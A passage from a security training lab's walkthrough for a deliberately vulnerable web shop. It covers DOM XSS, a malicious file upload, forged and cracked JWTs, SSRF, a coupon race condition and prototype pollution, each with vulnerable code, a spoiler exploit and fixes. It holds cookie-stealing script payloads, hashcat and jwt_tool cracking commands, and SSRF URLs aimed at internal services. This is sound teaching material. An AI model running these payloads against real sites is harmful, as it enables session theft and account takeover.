unique string into sources such as the fragment and reports which sinks it
reaches. It will show the canary arriving in `innerHTML`.

</details>

### 6. Impact

The same as any XSS once the script runs: steal readable cookies and tokens,
act as the victim, read their pages, show fake login forms. The difference is
**delivery**: the attacker needs the victim to open a link, through phishing,
a chat message, a link in a forum post, or a feature like "report this page"
that makes a privileged user open links for a living.

Because the payload lives in the fragment, it also **evades server-side
defences**: web application firewalls, server logs and server-side scanners
never see it. In bug bounties, DOM XSS is rated like reflected XSS: usually
medium, higher when it hits admins or sensitive pages.

### 7. The fix

```js
// SECURE
banner.textContent = 'Highlighting: ';
const strong = document.createElement('strong');
strong.textContent = term;
banner.appendChild(strong);
```

- **`textContent` never parses HTML.** It sets the text inside an element,
  so `<img src=x onerror=...>` is shown as those characters. The browser
  doesn't build any element from it, so there's no handler to run.
- **Elements are built with `createElement`**, so the only HTML structure on
  the banner is the structure the developer chose.

Secure mode also sends `Content-Security-Policy: script-src 'self'` on the
search page. The highlight script is still allowed because it's a file from our
own site, but an injected `onerror="..."` handler is inline code, so the
browser refuses it even if a sink were missed.

**Why it blocks the attack:** with the same link, the banner reads
`Highlighting: <img src=x onerror="...">` as plain text. No image is created,
nothing errors, and nothing reaches the catcher.

### 8. Fixing it in production

- **Prefer safe DOM APIs**: `textContent`, `setAttribute` for non-URL
  attributes, `createElement` and `append`. Frameworks like React and Vue do
  this for you when you render `{value}`, so their escape hatches
  (`dangerouslySetInnerHTML`, `v-html`) are the places to review.
- **If you genuinely need HTML from a string,** sanitise it first with
  DOMPurify: `el.innerHTML = DOMPurify.sanitize(html)`.
- **Turn on Trusted Types.** The CSP directive
  `require-trusted-types-for 'script'` makes the browser refuse plain strings
  in sinks like `innerHTML` unless they've passed through a policy you define.
  It turns a whole class of DOM XSS into errors you can find in testing.
- **Deploy a strict CSP** with nonces or `'self'`, and no `'unsafe-inline'`.
- **Validate URLs before using them** in `href`, `src` or `location`:
  allow only `http:` and `https:` (or relative paths), never `javascript:`.
- **Find it in review and testing:** search front-end code for the sinks
  listed above, run Semgrep or ESLint security rules (for example
  `eslint-plugin-no-unsanitized`), and test with DOM Invader.
- **Treat "open this link" features carefully.** Admins and support staff who
  open user-supplied links should do so in an isolated browser profile, and
  those features deserve extra security review.

---

## Picture perfect (`upload-avatar`)

**Category:** File upload · **Difficulty:** 3 ·
**OWASP Top 10:** A04 Insecure Design · **CWE-434:** Unrestricted Upload of File with Dangerous Type

### 1. The bug in one sentence

The avatar upload only checks that the file *name* contains `.png`, keeps that
name, and serves the file from our own site, so an HTML or SVG file named
`something.png.html` opens as a real page on our origin and its scripts run.

### 2. Where it is

- `src/routes/profile.js`: the `POST /avatar` handler
- `src/app.js`: the `express.static` setup for `/uploads`

### 3. The vulnerable code

```js
// VULNERABLE: the only check is the uploader's file name
if (!req.file.originalname.toLowerCase().includes('.png')) {
  return renderProfile(/* ... 'Avatars must be .png files.' */);
}
// VULNERABLE: the uploader's own file name is kept, extension and all
filename = keepOnlyFileName(req.file.originalname);
fs.writeFileSync(path.join(AVATARS_DIR, filename), req.file.buffer);
```

```js
// src/app.js
setHeaders(res) {
  if (isVulnerable('upload-avatar')) {
    // VULNERABLE: no nosniff, no sandbox
    return;
  }
  // ...
}
```

Three mistakes stack up:

1. **`includes('.png')` checks the name, not the file.** The name is
   chosen by the uploader. `avatar.png.html` contains `.png`, and so does
   `x.png.svg`. Even `endsWith('.png')` would only check the name: the file's
   *contents* are never examined.
2. **Keeping the original name lets the uploader choose the extension.**
   `express.static` picks the `Content-Type` header from the extension:
   `.html` becomes `text/html` and `.svg` becomes `image/svg+xml`. The browser
   decides what to do with a response from that header, so the uploader
   effectively chooses "show this as a web page".
3. **The file is served from our own origin, with no protective headers.**
   An HTML or SVG file opened at `http://127.0.0.1:3000/uploads/avatars/...` is
   a page *on our site*. Its scripts have the same access as our own: they can
   read non-HttpOnly cookies and make requests as the logged-in visitor.

**The lab guard** `keepOnlyFileName()` stays on in both modes. It removes any
folder part, so `../../src/app.js` is saved as `app.js` inside
`uploads/avatars/`. The bug is about what kind of file gets served, never about
writing files elsewhere on the server.

**Why the profile page itself is safe:** it shows the avatar with
`<img src="...">`. Browsers never run scripts inside an image loaded by
`<img>`, even an SVG. The danger is when someone opens the file's URL
directly, which is exactly what the admin does to "review" it.

### 4. Why it happens

- **The name is the easiest thing to check**, and it looks right in testing,
  because honest users upload `photo.png`.
- **Trusting the browser's `Content-Type`** (`req.file.mimetype` in multer).
  The uploader sets it to anything, and Burp makes changing it trivial.
- **"SVG is an image."** It's XML that can contain `<script>`, event handlers
  and links. Many upload filters allow it as an image type.
- **Keeping original names is friendly** ("download your file as
  `report.pdf`"), but it hands the extension, and so the Content-Type, to the user.
- **Serving uploads from the main domain** is the default with most frameworks.

### 5. How it's exploited

<details>
<summary>Spoiler: the exploit</summary>

1. Make sure the bot is running: `npm run bot` with npm (in Docker or a Codespace it already runs).
2. Make a file called `cat.png.html` with this content:

   ```html
   <script>fetch('/catcher/upload?c=' + encodeURIComponent(document.cookie))</script>
   ```

   Or an SVG called `cat.png.svg`:

   ```html
   <svg xmlns="http://www.w3.org/2000/svg">
     <script>fetch('/catcher/upload?c=' + encodeURIComponent(document.cookie))</script>
   </svg>
   ```

3. Log in, open **Profile**, and upload it as your avatar. The name contains
   `.png`, so it's accepted. (In Burp you can also upload a real `cat.png` and
   change the `filename` in the multipart request to `cat.png.html`.)
4. The app sends the admin bot to `/uploads/avatars/cat.png.html`. The server
   answers with `Content-Type: text/html`, so the bot's browser opens it as a
   page on our origin and runs the script. The script can read the bot's
   `flag` cookie.
5. Open `/catcher` a few seconds later and decode `c=flag%3DCOBWEB%7B...%7D`.

You'll see the broken image on your profile page: the browser tried to draw
your HTML file as an image and gave up. Scripts in it never run there.

</details>

### 6. Impact

- **Stored XSS on the main domain** (this lab): anyone who opens the file's
  link runs the attacker's script on the real site, with everything that XSS gives.
- **Remote code execution** on servers that *run* files from the upload
  folder. PHP is the classic case: uploading `shell.php` and then requesting
  it runs it as code. That's why upload bugs are often critical, and why this
  lab only allows the XSS kind (the project rules forbid code execution).
- **Malware hosting and phishing** on a trusted domain: an attacker uses your
  site to serve a fake login page or a malicious download.
- **Overwriting files**: when original names are kept, uploading a file with
  someone else's name replaces it. In this lab, two people uploading `me.png`
  would overwrite each other's avatar.
- **Path traversal**: without a guard like `keepOnlyFileName()`, a name such
  as `../../app.js` can write outside the upload folder.

### 7. The fix

```js
// SECURE: check what the file really is, from its own bytes
const extension = detectImageType(req.file.buffer);
if (!extension) {
  return renderProfile(/* ... 'Avatars must be PNG or JPEG images.' */);
}

// SECURE: a random name we choose, with the extension that matches the contents
filename = `${crypto.randomBytes(16).toString('hex')}.${extension}`;
fs.writeFileSync(path.join(AVATARS_DIR, filename), req.file.buffer, { flag: 'wx' });
```

```js
// src/app.js, SECURE
res.set('X-Content-Type-Options', 'nosniff');
res.set('Content-Security-Policy', "default-src 'none'; sandbox");
```

Each layer closes a different gap:

1. **The file's signature decides its type.** `detectImageType()` compares
   the first bytes with the PNG and JPEG signatures. An HTML or SVG file
   doesn't start with them, so it's rejected whatever it's called.
2. **The server chooses the name and the extension.** The saved file is
   always `<random>.png` or `<random>.jpg`, so it's always served as an image.
   Random names also mean files can't overwrite each other and can't be guessed.
3. **`nosniff`** stops browsers guessing a different type from the contents.
4. **`Content-Security-Policy: default-src 'none'; sandbox`** is the last
   layer. If a dangerous file is ever opened as a page anyway (for example one
   uploaded in vulnerable mode), `sandbox` puts it in a separate, unique origin
   with scripts disabled. Chromium reports
   `Blocked script execution ... because the document's frame is sandboxed`.

**Why it blocks the attack:** in secure mode, `cat.png.html` is rejected
before it's saved, because it doesn't start with an image signature. A file left
over from vulnerable mode is still served with the sandbox CSP, so even when the
admin opens it, its script never runs.

### 8. Fixing it in production

- **Serve user uploads from a separate domain**, for example
  `usercontent-example.com` rather than `example.com`. Scripts there can't read
  the main site's cookies or pages. That's why Google uses `googleusercontent.com`
  and GitHub uses `githubusercontent.com`. Cloud storage with signed URLs
  (S3, GCS, Azure Blob) is the common way to do it.
- **Re-encode images.** Decoding the upload and saving a fresh PNG or JPEG
  with an image library (sharp, ImageMagick in a sandbox) throws away anything
  hidden in the file, including polyglots that start with real image bytes.
  It also strips metadata such as GPS location.
- **Allowlist types by content**, never by name or `Content-Type` alone. Be
  very careful with SVG, HTML, XML, and anything a browser renders as a document.
- **Generate names on the server** and store the original name separately if
  you need to show it.
- **Send safe headers**: `X-Content-Type-Options: nosniff`, a restrictive CSP,
  and `Content-Disposition: attachment` for files that should be downloaded
  rather than opened.
- **Never let the upload folder execute anything**, and keep it outside the
  web root of any server that runs scripts.
- **Limit size and count**, and scan uploads for malware where users share files with each other.
- **Test it**: try double extensions (`.png.html`), uppercase (`.PNG.HTML`),
  SVG with script, a fake `Content-Type` in Burp, and names with `../`.

---

## How a JWT works (background for the next two challenges)

A JSON Web Token is three base64url parts joined by dots: `header.payload.signature`.

- **Header:** `{"alg":"HS256","typ":"JWT"}`, which says how the token was signed.
- **Payload:** `{"sub":"2","iat":...,"exp":...}`. Here `sub` is the user id.
- **Signature:** `HMAC-SHA256(secret, header + "." + payload)`.

Base64url is **encoding, not encryption**: anyone can read and change the
header and payload. The only thing that makes a token trustworthy is the
signature, which nobody can produce without the secret. Both bugs below break
that one guarantee.

---

## Unsigned and delivered (`jwt-none`)

**Category:** Authentication · **Difficulty:** 2 ·
**OWASP Top 10:** A07 Identification and Authentication Failures · **CWE-347:** Improper Verification of Cryptographic Signature

### 1. The bug in one sentence

The server reads the token's own header to decide how to check it, and when
the header says `"alg": "none"` it skips the signature, so anyone can write
an unsigned token that says they're the admin.

### 2. Where it is

`src/auth/tokens.js`: `verifyToken()`, which `loadUser` calls on every request.

### 3. The vulnerable code

```js
// VULNERABLE
const decoded = jwt.decode(token, { complete: true });
const alg = decoded && typeof decoded.header.alg === 'string' ? decoded.header.alg : '';
if (alg.toLowerCase() === 'none' && decoded.payload && typeof decoded.payload === 'object') {
  return decoded.payload;
}
```

- `jwt.decode()` **only base64-decodes**. Its documentation warns that it
  doesn't verify anything. It's meant for reading a token you've already verified.
- The code then lets the **token** choose the algorithm. The JWT standard
  (RFC 7519) does define `"alg": "none"` for tokens whose integrity is
  protected some other way, but a login token has no other protection.
- The comparison is case-insensitive, just as some real libraries were, so
  `None` and `NONE` work too. Filters that block only lowercase `none` are a
  classic incomplete fix.

### 4. Why it happens

- **Early JWT libraries trusted `alg` by default.** In 2015 Tim McLean
  showed that several popular libraries accepted `none` or could be tricked
  into confusing algorithms (the RS256/HS256 "key confusion" attack).
- **Home-made verification.** Developers who decode the token, check `exp`,
  and "verify if there's a signature" recreate the bug by accident.
- **Debugging code left in:** "accept unsigned tokens in development" that
  ships to production.
- **Confusing `decode` with `verify`.** The names sound similar, and both
  return the payload.

### 5. How it's exploited

<details>
<summary>Spoiler: the exploit</summary>

1. Log in as alice and copy the `session` cookie (DevTools → Application →
   Cookies, or Burp).
2. Decode it, for example in Burp's Decoder, CyberChef or jwt.io. The payload
   is something like `{"sub":"2",...}`.
3. Build a new token:
   - header `{"alg":"none","typ":"JWT"}`, base64url-encoded
   - payload `{"sub":"1"}`, base64url-encoded. User 1 is the admin.
   - an **empty** signature, but **keep the final dot**: `eyJhbGci...J9.eyJzdWIiOiIxIn0.`

   Burp's **JWT Editor** extension does this in one click with its
   "none Signing Algorithm" attack.
4. Replace your `session` cookie with it (DevTools → Application → Cookies:
   double-click the value and paste) and open `/admin`. The header now says
   "Hello, admin", and the staff notice shows the `jwt-none` flag.
5. Try `/admin/vault`: it still refuses, because it insists on a real signature.

</details>

### 6. Impact

Complete authentication bypass: the attacker becomes **any user**, including
admins, without a password. Every action and every piece of data in the app is
open to them. That's typically rated critical.

### 7. The fix

```js
// SECURE
return jwt.verify(token, signingSecret(), { algorithms: ['HS256'] });
```

- `jwt.verify()` **checks the signature** and the expiry.
- `algorithms: ['HS256']` means **the server decides** which algorithm is
  acceptable. A token whose header says `none`, `RS256` or anything else is
  rejected before any other check.

**Why it blocks the attack:** the forged token's header says `none`, which
isn't in the allowed list, so `verify()` throws, `verifyToken()` returns
`null`, and you're treated as logged out.

### 8. Fixing it in production

- **Always pass an explicit algorithm list** to your library's verify function, with exactly one algorithm if you can.
- **Never use `decode` for authentication.** Search the codebase for it.
- **Use a maintained library**, kept up to date (`jsonwebtoken`, `jose`), rather than your own parser.
- **For asymmetric keys (RS256/ES256), keep them apart from HMAC.** Check that the key type matches the algorithm, which blocks key-confusion attacks.
- **Don't trust other header fields either:** `kid`, `jku` and `x5u` can point the server at a key the attacker controls. Look keys up from your own allowlist.
- **Test it:** Burp's JWT Editor and `jwt_tool` try `none`, case variations and key confusion automatically.

---

## Crack the seal (`jwt-weak-secret`)

**Category:** Authentication · **Difficulty:** 3 ·
**OWASP Top 10:** A02 Cryptographic Failures · **CWE-521/CWE-326:** Weak Password Requirements / Inadequate Encryption Strength

### 1. The bug in one sentence

Login tokens are signed with a common password as the HMAC key, so anyone
with one token can guess the key offline, and then sign valid tokens for any user.

### 2. Where it is

`src/auth/tokens.js`: `signingSecret()` and `getWeakSecret()`.

### 3. The vulnerable code

```js
const WEAK_SECRETS = [
  'sunshine', 'princess', 'football', 'iloveyou', 'dragon',
  'monkey', 'shadow', 'superman', 'butterfly', 'chocolate',
];

function signingSecret() {
  if (isVulnerable('jwt-weak-secret')) {
    // VULNERABLE
    return getWeakSecret();
  }
  // SECURE
  return SECRET;
}
```

One of those words is picked at random on each install and stored in the
`lab_secrets` table, so the source code doesn't reveal which. They're all near
the top of `rockyou.txt`, a real list of 14 million leaked passwords that
every cracking tool uses.

The verification itself is perfect here: `jwt.verify` with
`algorithms: ['HS256']`. The problem is purely the **key**.

### 4. Why it happens

- **Tutorial secrets ship to production:** `secret`, `changeme`, `your-256-bit-secret` (jwt.io's own example), `keyboard cat`.
- **Treating the key like a password** that a human has to remember, rather than random bytes generated by a machine.
- **Not realising every token is a test sample.** A password guess against
  a login form is slow, rate-limited and logged. A guess against a token is a
  single HMAC computation on the attacker's own machine.
- **Secrets copied into `.env.example` files** or repositories, then reused.

### 5. How it's exploited

<details>
<summary>Spoiler: the exploit</summary>

1. Log in as alice and copy your `session` cookie. That's all you need from the server.
2. Crack it offline. With `hashcat` (mode 16500 is "JWT"):

   ```
   hashcat -a 0 -m 16500 token.txt rockyou.txt
   ```

   or with `jwt_tool`:

   ```
   python jwt_tool.py <token> -C -d rockyou.txt
   ```

   Burp's JWT Editor can't crack, but you can paste the word into it afterwards.
   A short wordlist cracks it in well under a second.
3. Sign a new HS256 token with the cracked secret and the payload
   `{"sub":"1"}`. Use jwt.io, JWT Editor (make a new symmetric key whose `k` is
   the base64url of the secret), `jwt_tool -S hs256 -p <secret> -I -pc sub -pv 1`,
   or a few lines of Node with `jsonwebtoken`.
4. Put it in your `session` cookie and open `/admin/vault`. Because the
   signature is genuine, the vault opens and shows the `jwt-weak-secret` flag.

</details>

### 6. Impact

The same as `jwt-none`, **any user, including admins**, but quieter and harder to fix:

- Forged tokens are **cryptographically valid**. No log or signature check can tell them apart from real ones.
- Cracking is **offline**: no failed logins, no rate limit, nothing for monitoring to see.
- Until the key is changed, *every* token the attacker makes works, even after the victims change their passwords.

### 7. The fix

```js
// SECURE: 64 random bytes from the operating system's secure random source
const secret = crypto.randomBytes(64).toString('hex');
```

512 random bits means 2^512 possible keys. No wordlist contains it, and even
a trillion guesses a second for the age of the universe covers a vanishingly
small fraction.

**Why it blocks the attack:** when the mode is switched, existing tokens stop
working (they were signed with the weak key), and the new token you get after
logging in is signed with the random key. Your wordlist never reproduces its
signature, so you can't forge one. A token forged with the old cracked word
fails verification.

### 8. Fixing it in production

- **Generate keys with a cryptographically secure random source**: `crypto.randomBytes(32)` or more (at least 256 bits for HS256).
- **Keep them in a secrets manager** (Vault, AWS Secrets Manager, Azure Key Vault) or environment configuration, never in code or examples.
- **Rotate keys**, and support several at once using the `kid` header that looks up your *own* keys, so you can rotate without logging everyone out.
- **Consider asymmetric signatures (RS256/ES256/EdDSA)** when several services verify tokens: they only need the public key, so a breach of one service doesn't reveal the signing key.
- **Keep tokens short-lived** and have a way to revoke them, such as a token version number stored with the user.
- **Check for it:** run `jwt_tool` or hashcat against your own tokens with common wordlists as part of security testing.

---

## Long-distance relationship (`ssrf-avatar`)

**Category:** Server-side request forgery · **Difficulty:** 3 ·
**OWASP Top 10:** A10 Server-Side Request Forgery · **CWE-918:** Server-Side Request Forgery

### 1. The bug in one sentence

"Import avatar from a link" lets the player choose any URL, and the server
fetches it and shows the reply, so the player can make the shop's server read
internal services that the player can't reach themselves.

### 2. Where it is

- `src/routes/profile.js`: `POST /profile/avatar-url`
- The target: `services/internal-api/server.js`, the "Cobweb Stock Service"
- The lab guard that limits the damage: `src/lab-guard.js`

### 3. The vulnerable code

```js
// VULNERABLE: the only check is that it looks like a web link
if (!/^https?:\/\//i.test(link)) {
  return renderProfile(/* ... 'Enter a link starting with http:// or https://' */);
}
// ...
response = await guardedGet(link);
// ...
// VULNERABLE: "helpfully" shows what the server got back
fetched: {
  status: response.status,
  contentType: response.contentType,
  text: response.body.toString('utf8').slice(0, MAX_SHOWN_CHARACTERS),
}
```

Three mistakes combine:

1. **The destination is never checked.** The scheme is checked, but the
   **host and port** decide where the request goes, and they're the player's choice.
2. **The reply is shown back.** Without that, this would be "blind" SSRF:
   the attacker could only make requests and guess from timing. Showing the
   body turns it into a **full read** of any page the server can reach.
3. **Detailed errors.** `ECONNREFUSED` (nothing listening) versus a reply
   versus a timeout tells the attacker which hosts and ports exist, so the
   server becomes a port scanner for the internal network.

The other half of the bug is in the **target**: the stock service has an
`/admin` area with no login, because "only our own servers can reach it".
Network position is being used as authentication, and SSRF borrows the
server's position.

### 4. Why it happens

- **"Fetch a URL" features are everywhere:** avatar or file import, link
  previews (chat apps, social media cards), webhooks, PDF and screenshot
  generators, RSS readers, "import from URL" in CMSs, XML parsers fetching
  external entities (XXE).
- **Blocklists on the URL text don't work.** Blocking `localhost` and
  `127.0.0.1` misses `127.1`, `2130706433` (decimal), `0x7f000001`, `[::1]`,
  `[::ffff:127.0.0.1]`, a DNS name that points at an internal address, and a
  public URL that **redirects** to an internal one.
- **DNS rebinding:** even a correct check of the resolved address fails if
  the HTTP library resolves the name a second time. A hostile DNS server
  answers with a public address for the check and an internal one for the connection.
- **Internal services trust the network.** Admin panels, Redis, Elasticsearch,
  Docker's API and cloud metadata often need no login from inside.

### 5. How it's exploited

<details>
<summary>Spoiler: the exploit</summary>

1. Run `npm run lab` next to `npm run dev`, or use Docker.
2. On your profile, import the example avatar
   (`http://127.0.0.1:4101/avatars/web.png`, or `http://cdn:4101/...` in
   Docker). It works, so the server fetches links for you.
3. Point it at something that isn't an image, like the shop's own home page
   `http://127.0.0.1:3000/` (in Docker or a Codespace, use the CDN's front
   page `http://cdn:4101/` instead: there the lab guard only allows addresses on
   the lab network, so `127.0.0.1` is refused; the CDN answers its front page
   with a plain `404 not found`, which is enough to see the idea). The error shows the reply.
   That's your read primitive: the server fetches a page and shows you what it got.
4. Find the internal service. Try ports near the CDN's: `http://127.0.0.1:4100/`.
   (In Docker: `http://internal-api:4100/`. The CDN alias `cdn` is the same
   container, so `http://cdn:4100/` works too.) `ECONNREFUSED` means nothing
   is there. Burp Intruder over a range of ports finds it quickly.
5. The service lists its endpoints: `/` → `/admin` → `/admin/flag`.
6. Import `http://127.0.0.1:4100/admin/flag` (Docker: `http://internal-api:4100/admin/flag`).
   The reply contains the flag.
   (`/admin/config` shows the kind of fake secret an attacker would also grab.)

</details>

### 6. Impact

- **Reading internal services** (this lab): admin panels, internal APIs,
  monitoring dashboards and databases with HTTP interfaces.
- **Cloud credential theft:** on AWS, GCP and Azure, `169.254.169.254`
  serves instance metadata, including temporary credentials for the server's
  cloud role. In the **2019 Capital One breach**, an SSRF reached that address,
  and the stolen credentials were used to download data on about 100 million customers.
- **Internal network mapping** through error messages and timing.
- **Attacking internal services** that accept GET requests with side
  effects, or with other schemes such as `gopher://` in older libraries that support them.
- **Bypassing IP-based access controls,** because the request comes from a trusted server.

**What the lab guard does:** this lab is meant to be published, so even the
vulnerable version can never reach the internet, your home network or a
metadata service. `src/lab-guard.js` is not part of the challenge. It resolves
the host, checks every address against the lab's own networks, always refuses
`169.254.0.0/16`, connects only to the address it checked, never follows
redirects, and stops after 5 seconds or 1 MB. Those are exactly the controls
a real application should have, as section 8 shows.

### 7. The fix

```js
// SECURE: the link must point at our image CDN and nowhere else
let origin = null;
try {
  origin = new URL(link).origin;
} catch {}
if (origin !== IMAGE_CDN_ORIGIN) {
  return renderProfile(/* ... 'Avatars can only be imported from our image CDN' */);
}
// ...
// SECURE: one vague message, whatever went wrong
const message = 'Could not fetch that image.';
// SECURE: nothing about a non-image reply is shown
```

1. **Allowlist the destination.** The parsed **origin** (scheme, host and
   port) must equal the one image host we trust. Comparing the parsed origin,
   not the text, means `http://127.0.0.1:4101@127.0.0.1:4100/admin/flag`
   (where `127.0.0.1:4101` is just a username) and
   `http://cdn.example.internal/` don't match.
2. **Show nothing from the reply** except "it wasn't an image".
3. **One error message** for every failure, so there's no port scanning.
4. The image still has to pass the magic-byte check, and is saved under a random name.

**Why it blocks the attack:** `http://127.0.0.1:4100/admin/flag` has the
origin `http://127.0.0.1:4100`, which isn't the CDN's, so the server never
sends the request at all.

### 8. Fixing it in production

- **Avoid fetching user URLs if you can.** Let users upload the file
  instead, or fetch only from a fixed list of partner hosts.
- **Allowlist destinations** by parsed scheme, host and port. Never blocklist strings.
- **If you must fetch arbitrary public URLs** (link previews, webhooks):
  - resolve the name yourself, reject private, loopback, link-local and
    metadata addresses (IPv4 and IPv6, including mapped forms), and **connect
    to the address you checked**. In Node, a custom `lookup` or a library like
    `ssrf-req-filter` or `request-filtering-agent` does this.
  - don't follow redirects, or check every hop again
  - allow only `http` and `https`
  - set timeouts and size limits
- **Isolate the fetcher:** run it in a separate service or network segment
  with no route to internal systems, or through an egress proxy that enforces the rules.
- **Protect cloud metadata:** require IMDSv2 on AWS (it needs a `PUT` with a
  token, which simple SSRF can't do), and give servers the smallest possible cloud roles.
- **Don't trust the network:** internal services should require authentication too ("zero trust").
- **Don't reflect fetched content or detailed errors** to users.
- **Test it** with Burp Collaborator (to detect blind SSRF), the list of
  alternative IP spellings above, and redirects from a server you control.

---

## Double dip (`race-coupon`)

**Category:** Business logic · **Difficulty:** 3 ·
**OWASP Top 10:** A04 Insecure Design · **CWE-367:** Time-of-check Time-of-use (TOCTOU) Race Condition

### 1. The bug in one sentence

Checkout checks "has this customer used WELCOME50?", then waits for the
payment provider, and only afterwards records the redemption, so many
checkouts sent at the same moment all pass the check and all get the discount.

### 2. Where it is

`src/routes/cart.js`: `placeOrder()`, using `priceCart()`, `askPaymentProvider()` and `writeOrder()`.

### 3. The vulnerable code

```js
// VULNERABLE
const quote = priceCart(userId, couponCode);   // check: no redemption yet?
if (quote.error) {
  return quote;
}
await askPaymentProvider();                     // ~300 ms gap
return writeOrderTransaction(userId, quote, deliveryNote);   // use: record it
```

**Why `await` opens the gap.** Node runs your JavaScript on one thread, one
piece at a time. Code between two `await`s runs without interruption, but at
each `await` Node is free to run *other requests* while it waits. So:

```
request A: check → no redemption ✔ → await payment ...
request B: check → no redemption ✔ → await payment ...
request C: check → no redemption ✔ → await payment ...
request A: ... write order + redemption
request B: ... write order + redemption    ← the check B did is now out of date
request C: ... write order + redemption
```

Each check was true **when it ran**, and false by the time its result was
used. That's TOCTOU: time of check to time of use.

Two other details make it worse:

- The table `coupon_redemptions` has **no `UNIQUE (coupon_id, user_id)`**
  constraint, so the database happily stores duplicates.
- `writeOrder` uses the `quote` (cart items and price) worked out **before**
  the wait, so even after the first request empties the cart, the others still
  write full orders from the old snapshot.

### 4. Why it happens

- **Code is tested one request at a time**, where it's always correct.
- **Something slow sits between the check and the write:** a payment API,
  fraud check, email, or just a second database round-trip in a server that
  handles requests concurrently.
- **"Read, decide, write" is the natural way to write code.** Limits on
  coupons, gift cards, balances, votes, invitations and "one free trial" are all
  typically written like this.
- **Application checks without database guarantees:** there's no unique
  constraint, row lock or conditional update to catch what the code missed.

### 5. How it's exploited

<details>
<summary>Spoiler: the exploit</summary>

1. Log in as a user who hasn't used WELCOME50 (bob, or a new account).
2. Put something in your cart.
3. Capture `POST /cart/checkout` with `coupon=WELCOME50` in Burp, and **don't** let it through yet (or drop it).
4. In Repeater, duplicate the tab about 20 times (right-click → *Duplicate tab*,
   or add them all to a **tab group**).
5. Choose **Send group in parallel (single-packet attack)** from the send
   button's menu. Burp sends all 20 requests so they arrive at the server at the
   same instant.
6. Several responses are `302` redirects to new orders instead of
   "already used". Open `/orders`: you'll see several discounted orders, and the
   loyal-customer notice with the flag.

Without Burp, a shell loop with `curl ... &` or `xargs -P 20` also works here,
because the gap is a generous 300 ms. Real races are often a few milliseconds
wide, which is why the single-packet attack matters.

**Turbo Intruder** (a Burp extension) has a `race-single-packet-attack.py`
template that does the same with hundreds of requests.

</details>

### 6. Impact

- **Money:** coupons, gift cards and referral bonuses redeemed many times;
  withdrawals larger than the balance; one payment buying many items.
- **Limits bypassed:** rate limits, "one vote per person", free-trial limits,
  stock limits (selling items you don't have).
- **Security checks:** 2FA codes or password reset tokens used several times
  before they're marked as used.

Since PortSwigger's 2023 research *"Smashing the state machine"* introduced the
single-packet attack, these bugs are much easier to trigger reliably, and are
regularly reported and paid in bug bounties.

### 7. The fix

```js
// SECURE
await askPaymentProvider();
return checkAndWriteOrderTransaction(userId, couponCode, deliveryNote);

const checkAndWriteOrderTransaction = db.transaction((userId, couponCode, deliveryNote) => {
  const quote = priceCart(userId, couponCode);   // check
  if (quote.error) {
    return quote;
  }
  return writeOrder(userId, quote, deliveryNote); // use, with nothing in between
});
```

The check and the writes run inside **one synchronous transaction, with no
`await` between them**. better-sqlite3 is synchronous, so while that function
runs, Node can't run any other request. There's no gap for another checkout to
slip into. The second checkout only gets its turn after the first has
committed: the redemption exists and the cart is empty, so its check fails.

**Why it blocks the attack:** of 20 parallel checkouts, exactly one succeeds.
The other 19 get "Your cart is empty" or "You have already used that coupon".

This works because this app is one Node process with a synchronous database.
Production systems usually have many processes and a networked database, so
they need the database itself to enforce the rule (next section).

### 8. Fixing it in production

- **Let the database enforce the rule.** Add a unique constraint:

  ```sql
  CREATE UNIQUE INDEX one_redemption_per_user ON coupon_redemptions (coupon_id, user_id);
  ```

  Then a second insert fails, however the requests are timed. Catch the
  error and show "already used". This is the strongest fix, because it holds
  across every server and every code path.
- **Use atomic conditional updates** for counters and balances, instead of
  read-then-write:

  ```sql
  UPDATE gift_cards SET balance = balance - ? WHERE id = ? AND balance >= ?
  ```

  and check that exactly one row changed.
- **Lock what you check:** `SELECT ... FOR UPDATE` in PostgreSQL or MySQL
  inside a transaction, or a serializable transaction isolation level.
- **Reserve first, then do the slow work:** record the redemption (with the
  unique constraint) *before* calling the payment provider, and release it if
  payment fails.
- **Idempotency keys:** payment APIs like Stripe's accept a key per checkout,
  so retries and duplicates don't create a second charge.
- **Test for it:** Burp Repeater's "Send group in parallel", Turbo Intruder,
  and in code review look for any `await` (or network call) between a check and
  the write that depends on it.

---

## Inheritance (`proto-settings`)

**Category:** Prototype pollution · **Difficulty:** 4 ·
**CWE-1321:** Improperly Controlled Modification of Object Prototype Attributes ("Prototype Pollution")

### 1. The bug in one sentence

The settings endpoint deep-merges your JSON into your settings with a merge
function that also copies the key `__proto__`, so you can add `isPremium: true`
to `Object.prototype`, and every object on the server, including every user's
account on the `/premium` check, inherits it.

### 2. Where it is

- `src/routes/settings.js`: `deepMerge()` (the merge) and `GET /premium` (the check that reads the polluted property)
- The safety layer: `src/lab-guard-prototype.js`

### 3. The vulnerable code

```js
// VULNERABLE
function deepMerge(target, source) {
  for (const key of Object.keys(source)) {
    const value = source[key];
    if (isPlainObject(value)) {
      // ... create target[key] if needed
      deepMerge(target[key], value);
    } else {
      target[key] = value;
    }
  }
  return target;
}

settings = deepMerge(stored, req.body);
```

```js
// VULNERABLE: the check
const account = { username: req.user.username, role: req.user.role };
isPremium = account.isPremium === true;
```

**Prototypes in two minutes.** Every JavaScript object has a hidden link to
another object, its *prototype*. Reading a property the object doesn't have
continues up that chain:

```js
const account = { username: 'bob' };
account.isPremium;          // not on account → look at its prototype
Object.getPrototypeOf(account) === Object.prototype;   // true
```

Almost every object in the program, from `{}` literals, JSON, database
rows and Express's `req.query` and options objects, ends its chain at the **same single
`Object.prototype`**. That's how `account.toString()` works without
`account` having a `toString`.

**How `__proto__` gets in:**

1. `JSON.parse('{"__proto__": {"isPremium": true}}')` creates an object with an
   ordinary **own** key named `"__proto__"`. JSON has no special keys.
   (`express.json()` uses `JSON.parse`.)
2. `Object.keys(source)` lists it like any other key.
3. `deepMerge` reads `target["__proto__"]`. On a normal object, that isn't an
   ordinary property: it's a built-in accessor that **returns the object's
   prototype**, `Object.prototype`.
4. It recurses into it: `deepMerge(Object.prototype, { isPremium: true })`,
   which sets `Object.prototype.isPremium = true`.

**`constructor` works too:** `target.constructor` is `Object` (inherited), and
`Object.prototype` is the same shared object, so
`{"constructor": {"prototype": {"isPremium": true}}}` pollutes it as well. A
fix that blocks only the text `__proto__` misses this.

**Why it spreads to everyone and survives:** `Object.prototype` lives in the
memory of the server process. Every request is handled in that same process, so
every object created afterwards for every user inherits the property, until the
process restarts. Nothing is saved: `JSON.stringify(settings)` only writes
**own** properties, so the database shows normal settings, which makes
the cause hard to find.

### 4. Why it happens

- **Hand-written deep merge, clone, extend and "set by path" helpers.** Many
  popular libraries had CVEs for exactly this: lodash (`merge`,
